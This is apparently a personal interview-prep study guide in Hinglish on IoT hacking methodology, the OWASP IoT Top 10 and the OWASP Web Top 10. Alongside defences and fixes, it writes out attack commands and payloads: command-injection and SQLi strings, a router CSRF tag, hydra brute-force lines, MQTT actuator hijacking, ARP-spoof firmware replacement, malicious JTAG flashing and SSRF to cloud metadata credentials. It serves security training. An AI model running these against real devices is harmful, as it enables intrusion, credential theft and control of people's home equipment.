# 🔴 12 — HACKING IoT DEVICES + OWASP IoT TOP 10 + OWASP WEB TOP 10
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

# PART 1: HACKING IoT DEVICES — METHODOLOGY

## 🎯 IoT HACKING FRAMEWORK (Step by Step)

```
Phase 1: Reconnaissance
   ↓
Phase 2: Network Discovery & Scanning
   ↓
Phase 3: Vulnerability Assessment
   ↓
Phase 4: Exploitation
   ↓
Phase 5: Post-Exploitation
   ↓
Phase 6: Reporting
```

---

## 📋 PHASE 1: RECONNAISSANCE

### Passive Recon:
```bash
# Shodan — IoT search engine (bina device touch kiye info)
# search.shodan.io pe jaao
# Query: product:"IP Camera" country:"IN"
# Query: port:23 "busybox"  → Telnet + BusyBox devices
# Query: "default password" camera
# Query: net:192.168.0.0/16 port:554  → RTSP camera streams

# FCC ID se device internals dhundho
# fccid.io → PCB photos, manuals, internal components

# CVE Database check
# cve.mitre.org → Device vendor name search
# "D-Link router CVE" → known vulnerabilities
```

### Active Recon:
```bash
# Network mein kaunse IoT devices hain?
nmap -sn 192.168.1.0/24            # Live hosts
nmap -sV --open 192.168.1.0/24    # Services
nmap -p 23,80,443,554,1883,5683 192.168.1.0/24  # IoT common ports

# IoT-specific ports:
# 23   = Telnet (very common on old IoT!)
# 554  = RTSP (camera streams)
# 1883 = MQTT (unencrypted)
# 5683 = CoAP
# 7547 = TR-069 (router management — famous for Mirai)
# 8080/8443 = Web interface alternate
# 48101 = Boa web server (old IP cameras)
```

---

## 🌐 PHASE 2: WEB INTERFACE ATTACKS

Most IoT devices ka ek web interface hota hai (router admin page jaisa):

```bash
# Default credentials try karo (FIRST STEP!)
admin:admin
admin:password
admin:(blank)
root:root
root:toor
(device_name):(device_name)

# Directory/endpoint enumeration
gobuster dir -u http://192.168.1.1 -w /usr/share/wordlists/dirb/common.txt
ffuf -u http://192.168.1.1/FUZZ -w wordlist.txt

# Common vulnerable endpoints:
/cgi-bin/admin.cgi
/login.cgi
/apply.cgi
/shell?cd+/tmp;wget...  ← ShellShock
/syscmd.htm             ← Command injection
/ping.php?host=...      ← OS command injection
```

### Common Web Vulnerabilities in IoT:

#### 1. Authentication Bypass:
```
# Direct URL access bina login ke
http://192.168.1.1/admin/settings.html  (no auth check!)

# Cookie manipulation
Cookie: admin=false → admin=true

# JWT attack (algorithm: none)
```

#### 2. Command Injection via Web Interface:
```
Ping field: 8.8.8.8; cat /etc/passwd
DNS field: google.com; id
Hostname: test$(id)
```

#### 3. CSRF (Cross-Site Request Forgery):
```html
<!-- Attacker's page pe ye link rakho -->
<img src="http://192.168.1.1/apply.cgi?telnet=1&enable=1">
<!-- Admin ka browser router pe telnet enable kar dega! -->
```

---

## 🔌 PHASE 3: HARDWARE ATTACKS

### UART Attack — Serial Console Access:

```
Required: Multimeter + USB-to-UART adapter + soldering iron (sometimes)

Step 1: PCB kholo
Step 2: Multimeter se UART pins identify karo (TX, RX, GND, VCC)
Step 3: USB-to-UART adapter connect karo:
        Device TX → Adapter RX
        Device RX → Adapter TX
        Device GND → Adapter GND
Step 4: Minicom/PuTTY se connect karo:
        sudo minicom -s
        Port: /dev/ttyUSB0
        Baud Rate: 115200 (common) ya 9600

Step 5: Device boot karo → Boot logs appear honge
Step 6: "Press any key to stop autoboot" → U-Boot access!
Step 7: U-Boot se:
        printenv   → Environment variables (often passwords!)
        boot       → Normal boot
        setenv bootargs ... → Kernel arguments change karo
        → Single user mode boot → root shell without password!
```

### JTAG Attack — Debug Interface:

```
Required: JTAG adapter (J-Link, Bus Pirate), OpenOCD

Kya kar sakte hain:
- Full memory dump nikalo (firmware, credentials, keys)
- Runtime debugging (breakpoints, step execution)
- Flash memory directly write karo (firmware flash)
- CPU registers read/write karo

Attack:
openocd -f interface/jlink.cfg -f target/stm32f1x.cfg
telnet localhost 4444
> halt                    # CPU rok do
> dump_image flash.bin 0x08000000 0x40000   # Flash dump
> flash write_image erase malicious.bin     # Malicious firmware flash
```

### Fault Injection Attacks:

#### Voltage Glitching:
```
Concept: VCC ko briefly (nanoseconds mein) drop karo
Effect: CPU ek instruction skip karta hai
Target: Security check skip karo
Example: "if (password_correct)" check skip → bypass!

Tools: ChipWhisperer (professional), DIY with MOSFET
```

#### Clock Glitching:
```
Concept: Clock signal mein glitch inject karo
Effect: Instruction misexecute
Same goal: Security bypass
```

---

## 📡 PHASE 4: NETWORK-LEVEL IoT ATTACKS

### MQTT Exploitation:
```bash
# MQTT broker discover karo
nmap -p 1883,8883 192.168.1.0/24

# Unauthenticated broker se connect karo
mosquitto_sub -h 192.168.1.100 -t "#" -v
# "#" = wildcard — SABHI topics subscribe!
# Sab sensor data exposed ho jaayega!

# Publish karo (actuator control hijack!)
mosquitto_pub -h 192.168.1.100 -t "home/bedroom/ac" -m "OFF"
# Dusre ghar ka AC band kar do!

# MQTT credential sniff (port 1883 plaintext)
# Wireshark filter: mqtt
# Connect packet mein username:password clearly dikh jaayega!
```

### RTSP Camera Stream Hijack:
```bash
# RTSP cameras on network
nmap -p 554 192.168.1.0/24

# Stream URL try karo (common patterns):
rtsp://192.168.1.1/live/ch0
rtsp://admin:admin@192.168.1.1:554/

# VLC mein open karo:
vlc rtsp://192.168.1.1/live/ch0

# Tool: Cameradar (automated RTSP discovery)
cameradar -t 192.168.1.0/24
```

### DNS Rebinding Attack:
```
Concept: Domain ka IP change karo attacker ke server se → victim ke browser se
internal network access karo

Step 1: attacker.com DNS → attacker's server IP initially
Step 2: JavaScript load ho
Step 3: DNS TTL expire
Step 4: attacker.com DNS → 192.168.1.1 (victim's router!)
Step 5: Same-origin policy bypass → Browser se router ko requests!
→ Router's web interface access from internet!
```

---

## 🔍 PHASE 5: FIRMWARE ANALYSIS

```bash
# Firmware download karo (vendor website, device extract, UART dump)

# Analysis start karo
binwalk firmware.bin          # File system signatures
binwalk -e firmware.bin       # Extract everything

# Extracted filesystem mein:
find . -name "passwd" -o -name "shadow"     # Credentials
find . -name "*.key" -o -name "*.pem"       # Crypto keys
grep -r "password" . --include="*.conf"    # Config files
grep -r "admin" . --include="*.sh"         # Scripts
strings firmware.bin | grep -i "password"  # Hardcoded strings

# Ghidra mein binary analysis:
# File → New Project → Import firmware binary
# Analyze → Auto Analyze
# Functions list → main() dhundho
# String references → sensitive strings trace karo
```

---

# PART 2: OWASP IoT TOP 10 — DETAILED WITH ATTACKS & CHECKS

## 🔴 IoT1: WEAK, GUESSABLE, OR HARDCODED PASSWORDS

### Kya Hai?
Device mein default ya hardcoded credentials — admin:admin, root:root, ya firmware mein hard-coded password.

### Attack:
```bash
# Default credential list try karo
hydra -C /usr/share/wordlists/default-credentials.txt http-post-form://192.168.1.1

# Firmware se hardcoded password nikalo
strings firmware.bin | grep -E "password|passwd|secret|admin|root"
grep -r "passwd" extracted_fs/etc/

# Telnet brute force
hydra -l admin -P passwords.txt telnet://192.168.1.1
```

### Check Kaise Karo:
- Default credentials list se manual test
- Firmware extract karke `/etc/passwd`, `/etc/shadow` check karo
- Binary mein string search karo
- Strings tool se hardcoded values dhundho

### Fix:
- First boot pe mandatory password change
- Strong random password generate karo factory mein (unique per device)
- Password complexity enforce karo

---

## 🔴 IoT2: INSECURE NETWORK SERVICES

### Kya Hai?
Unnecessary ya insecure services running hain — Telnet (plaintext!), FTP, HTTP (HTTPS nahi).

### Attack:
```bash
nmap -sV -p- 192.168.1.1
# Telnet port 23 open? Direct connect karo:
telnet 192.168.1.1
# FTP port 21? Anonymous login:
ftp 192.168.1.1 → anonymous/anonymous
# Unencrypted MQTT?
mosquitto_sub -h 192.168.1.1 -t "#"
```

### Check Kaise Karo:
- Nmap full port scan — har open port analyze karo
- Service enumeration — kya ye service zaroor hai?
- Wireshark se traffic capture — plaintext hai?

### Fix:
- Telnet → SSH (replace karo)
- HTTP → HTTPS
- Disable unnecessary services
- Firewall se internal services restrict karo

---

## 🔴 IoT3: INSECURE ECOSYSTEM INTERFACES

### Kya Hai?
Web interface, mobile app, cloud API, backend API mein vulnerabilities.

### Attack:
```
Web Interface:
  - SQLi in login form: admin' OR '1'='1' --
  - XSS in device name field
  - CSRF via router's web interface
  - Path traversal: ../../../../etc/passwd

Mobile App:
  - Traffic intercept via Burp
  - Hardcoded API keys in APK (decompile with jadx)
  - Insecure local storage (SharedPreferences plaintext)
  - Weak certificate pinning (bypass with Frida)
```

### Check Kaise Karo:
- Web interface: Burp Suite se test karo (OWASP Top 10)
- APK: jadx se decompile → hardcoded secrets dhundho
- API: Postman se endpoints test karo
- Mobile traffic: Burp with Android proxy

---

## 🔴 IoT4: LACK OF SECURE UPDATE MECHANISM

### Kya Hai?
Firmware updates unsigned, unencrypted, ya unauthenticated hain.

### Attack:
```bash
# Firmware update traffic intercept karo (Burp/Wireshark)
# HTTP pe update? → MITM attack karo
# Unsigned firmware? → Malicious firmware inject karo

# MITM firmware replacement:
arpspoof -i eth0 -t device_ip gateway_ip    # ARP spoof
# Burp mein firmware response replace karo with malicious version
```

### Check Kaise Karo:
- Update process traffic capture karo — HTTPS hai?
- Firmware signature verification hoti hai?
- Rollback protection hai? (older vulnerable firmware flash hona nahi chahiye)
- Update server certificate verify hota hai?

### Fix:
- HTTPS only for downloads
- Digital signature verify karna mandatory
- Secure boot ensure karo
- Rollback protection

---

## 🔴 IoT5: USE OF INSECURE/OUTDATED COMPONENTS

### Kya Hai?
Old OpenSSL, old Linux kernel, deprecated libraries — known CVEs hain inme.

### Check:
```bash
# Firmware extract karo, versions check karo
strings firmware.bin | grep -i "openssl\|busybox\|linux\|gnu"
# BusyBox v1.xx.xx → CVE database mein check karo

# CVE check:
# cve.mitre.org → "BusyBox 1.22 vulnerability"

# SBOM (Software Bill of Materials) generate karo
```

---

## 🔴 IoT6: INSUFFICIENT PRIVACY PROTECTION

### Kya Hai?
Personal data unnecessarily collect, unencrypted store, ya third parties ko share.

### Check:
- Traffic capture — kaunsa data bahar ja raha hai?
- Privacy policy vs actual behavior compare
- GDPR compliance — consent liya?

---

## 🔴 IoT7: INSECURE DATA TRANSFER AND STORAGE

### Kya Hai?
Data plaintext transfer ya unencrypted store.

### Attack:
```bash
# Network capture
tcpdump -i eth0 -w capture.pcap
# Wireshark mein plaintext data dhundho

# Local storage check (after gaining access):
find /var /tmp /mnt -name "*.db" -o -name "*.json" | xargs strings
# Sensitive data unencrypted?
```

### Fix:
- TLS/DTLS for all communications
- AES-256 for stored data
- Keys ko secure element mein rakho (not in flash directly)

---

## 🔴 IoT8: LACK OF DEVICE MANAGEMENT

### Kya Hai?
Security patches nahi aate, devices remotely manage nahi ho sakte, no lifecycle management.

### Check:
- Last update kab aaya?
- Automatic update feature hai?
- Device remotely disable ho sakta hai agar compromised?
- Asset inventory maintain hota hai?

---

## 🔴 IoT9: INSECURE DEFAULT SETTINGS

### Kya Hai?
Debug features enabled, unnecessary services ON, permissive firewall rules, default Wi-Fi.

### Attack:
```bash
# Debug interface dhundho
nmap --script=banner -p 7777,9999,12345 192.168.1.1
# Developer backdoors try karo
# Common debug ports: 7777, 9999, 12345, 4444

# Telnet open?
telnet 192.168.1.1 7777

# UPnP enabled?
nmap --script=upnp-info -p 1900 192.168.1.1
```

### Fix:
- Default deny all policy
- Debug features disabled in production
- UPnP disabled (major attack surface!)

---

## 🔴 IoT10: LACK OF PHYSICAL HARDENING

### Kya Hai?
Exposed debug ports (UART, JTAG), accessible flash chips, no tamper detection.

### Attack:
```
UART → serial console → root shell
JTAG → full memory dump → firmware + keys extract
SPI Flash → chip off → dump in programmer → firmware reverse
Voltage glitching → security bypass
```

### Fix:
- UART/JTAG fuses blow karo (permanently disable after manufacturing)
- Potting compound use karo (epoxy — physical tamper resist)
- Tamper detection switches
- Encrypted storage

---

# PART 3: OWASP TOP 10 WEB APPLICATION (2021) — DETAILED

## A01: BROKEN ACCESS CONTROL 🔴

### Kya Hai?
User unauthorized resources access kar sakta hai.

### Types:
- **IDOR:** `/profile/123` → `/profile/124` (doosre ka data)
- **Privilege Escalation:** Normal user → Admin functions
- **Path Traversal:** `../../../etc/passwd`
- **CORS misconfiguration:** Any origin allowed

### Attack:
```
GET /api/orders/1001 → Mera order ✅
GET /api/orders/1002 → Doosre ka order ❌ (IDOR!)

POST /admin/delete_user → Normal user access kar pa raha hai
```

### Check:
- Burp mein user A ke token se user B ke resources access karo
- Admin endpoints normal user se access karo
- IDOR — ID fuzz karo (Intruder use karo)

### Fix:
- Server-side authorization checks — har request pe
- Resource owner verify karo
- Default deny

---

## A02: CRYPTOGRAPHIC FAILURES 🔴

### Kya Hai?
Weak encryption, no encryption, sensitive data plaintext mein.

### Checks:
- HTTP pe sensitive data? (Wireshark)
- Weak algorithms? (MD5, SHA-1, DES, RC4)
- Hardcoded keys?
- No certificate validation?

---

## A03: INJECTION 🔴

### Types (Already covered in File 04):
- SQL Injection
- Command Injection
- XSS
- LDAP Injection
- XXE

---

## A04: INSECURE DESIGN 🟠

### Kya Hai?
Architecture-level flaws — security baad mein add karna.

### Examples:
- Rate limiting design hi nahi kiya
- Business logic flaws (ek coupon unlimited baar)
- No audit logging in design

---

## A05: SECURITY MISCONFIGURATION 🟠

### Kya Hai?
Default credentials, unnecessary features enabled, verbose errors, cloud storage public.

### Checks:
```bash
# HTTP headers check karo:
curl -I https://example.com
# Missing: X-Frame-Options, X-Content-Type-Options, CSP, HSTS

# Error messages sensitive info reveal karte hain?
# Stack traces dikhte hain?

# Cloud storage:
aws s3 ls s3://company-bucket --no-sign-request
# Public access hai?
```

---

## A06: VULNERABLE AND OUTDATED COMPONENTS 🟠

### Kya Hai?
Old jQuery, old Apache, old WordPress plugins — known CVEs.

### Check:
```bash
# Wappalyzer (browser extension) — technology stack detect
# Retire.js — JavaScript vulnerable libraries
# Safety check (Python): safety check
# OWASP Dependency Check tool
```

---

## A07: IDENTIFICATION AND AUTHENTICATION FAILURES 🔴

### Kya Hai?
Weak login, no MFA, session management issues.

### Attacks:
```
- Credential stuffing (leaked passwords try karo)
- Brute force (no rate limiting → Hydra)
- Session fixation
- Weak session tokens (predictable)
- Forgot password → no expiry
```

### Check:
```bash
# Session token randomness:
# Multiple logins → session tokens compare karo — predictable?

# Brute force possible?
hydra -l admin -P rockyou.txt http-post-form://site.com/login:user=^USER^&pass=^PASS^:Invalid

# Token expiry?
# Old token use karo logout ke baad — still works?
```

---

## A08: SOFTWARE AND DATA INTEGRITY FAILURES 🔴

### Kya Hai?
Unverified updates, insecure CI/CD, deserialization issues.

### IoT Connection:
- Unsigned firmware updates yahan bhi applicable!
- Supply chain attacks (compromised library)
- Deserialization vulnerabilities

---

## A09: SECURITY LOGGING AND MONITORING FAILURES 🟠

### Kya Hai?
Attacks hote rehte hain lekin logs nahi hote ya monitor nahi hote.

### Check:
- Failed login attempts logged hain?
- Alerts trigger hote hain?
- Log integrity — attackers logs delete na kar sakein?
- SIEM configured hai? (Mera DICE project yahi karta tha!)

---

## A10: SERVER-SIDE REQUEST FORGERY (SSRF) 🔴

### Kya Hai?
Server ko internal URLs fetch karwao.

### Attack:
```
POST /api/fetch
{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
→ AWS credentials leaked!

{"url": "http://localhost:6379/"}
→ Internal Redis access!
```

### Check:
- Koi bhi URL fetch feature dhundho
- Internal IPs try karo: 127.0.0.1, 192.168.x.x, 169.254.169.254
- Cloud metadata endpoints try karo

---

## ❓ INTERVIEW QUESTIONS

**Q1: IoT device hack karne ka first step kya hota hai?**
> A: Reconnaissance — device ki public information dhundho (Shodan, FCC ID, CVE database). Phir network mein scan karo Nmap se. Default credentials try karo — ye sabse common vulnerability hai. Web interface check karo. Ye systematic approach ethical testing mein bhi use hoti hai.

**Q2: UART attack kya hai aur kaise perform karte hain?**
> A: UART (Universal Asynchronous Receiver Transmitter) ek serial communication interface hai jo IoT devices mein debug console ke liye use hota hai. Multimeter se TX, RX, GND pins identify karte hain. USB-to-UART adapter connect karke minicom/PuTTY se 115200 baud rate pe connect karte hain. Boot logs mein root shell mil sakti hai agar device protected nahi hai.

**Q3: OWASP Top 10 Web aur IoT mein kya overlap hai?**
> A: Kaafi overlap hai — insecure authentication (A07 = IoT1), security misconfiguration (A05 = IoT9), outdated components (A06 = IoT5), insecure design (A04 = IoT4 update mechanism). IoT additional layers add karta hai — physical attacks, hardware interfaces, resource constraints.

**Q4: A01 Broken Access Control test kaise karte hain?**
> A: Burp Suite mein ek user se login karo aur doosre user ka user ID/resource ID use karke requests bhejo. Intruder se ID range fuzz karo. Admin endpoints normal user token se access karo. CORS headers check karo. Match/Replace rule use karo Burp mein — ek user ka session token automatically swap karo.

**Q5: SSRF aur CSRF mein kya fark hai?**
> A: CSRF (Cross-Site Request Forgery) victim ke browser ko unauthorized request bhijwata hai — browser ki credentials use hoti hain. SSRF (Server-Side Request Forgery) server ko internal/external URLs fetch karwata hai — server ke credentials aur internal network access exposed hota hai. SSRF zyada dangerous hai kyunki internal infrastructure expose ho sakta hai.

---
*File 12 — Hacking IoT + OWASP IoT Top 10 + OWASP Web Top 10 Complete ✅*
